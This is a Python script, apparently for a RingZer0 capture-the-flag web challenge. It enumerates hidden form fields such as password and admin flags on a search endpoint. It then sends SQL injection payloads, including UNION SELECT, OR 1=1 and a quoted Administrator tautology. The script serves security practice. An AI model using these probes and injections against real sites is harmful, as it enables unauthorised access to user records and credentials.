#!/usr/bin/env python3
import itertools
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"


def post(data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={"User-Agent": "codex-ctf-field-probe/1.0", "Content-Type": "application/x-www-form-urlencoded"},
    )
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", errors="replace")


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", s)).strip()


def count_cards(s):
    return s.count('<div class="card">')


def main():
    fields = [
        "user##id", "user##login", "user##password", "user##organization", "user##name",
        "user##firstname", "user##lastname", "user##first_name", "user##last_name",
        "user##role", "user##admin", "user##is_admin", "user##flag",
        "user_attribute##user_id", "user_attribute##key", "user_attribute##value",
        "user_attribute##region", "user_attribute##farmer_type", "user_attribute##flag",
    ]
    values = ["1", "Administrator", "admin", "FLAG", "North", "Skirkland", "Cow", "%", "_", ""]
    for field, val in itertools.product(fields, values):
        data = {"search": "search", field: val}
        try:
            text = post(data)
        except Exception as e:
            print(f"ERR {field}={val!r}: {e}")
            continue
        cc = count_cards(text)
        c = clean(text)
        interesting = (
            cc not in (0, 20)
            or "Administrator" in c
            or "Invalid" in c
            or "Warning" in c
            or "SQL" in c
            or "FLAG-" in c
        )
        if interesting:
            print(f"\n=== {field}={val!r} cards={cc}")
            print(c[:1000])

    # Targeted operator-ish values.
    payloads = [
        ("org_sql_union", {"search": "search", "user##organization": "' UNION SELECT 1-- -"}),
        ("id_sql_or", {"search": "search", "user##id": "1 OR 1=1"}),
        ("login_sql_or", {"search": "search", "user##login": "Administrator' OR '1'='1"}),
        ("attr_key_flag", {"search": "search", "user_attribute##key": "flag"}),
        ("attr_value_flag", {"search": "search", "user_attribute##value": "FLAG"}),
    ]
    for name, data in payloads:
        text = post(data)
        print(f"\n### payload {name} cards={count_cards(text)}")
        print(clean(text)[:2000])


if __name__ == "__main__":
    main()
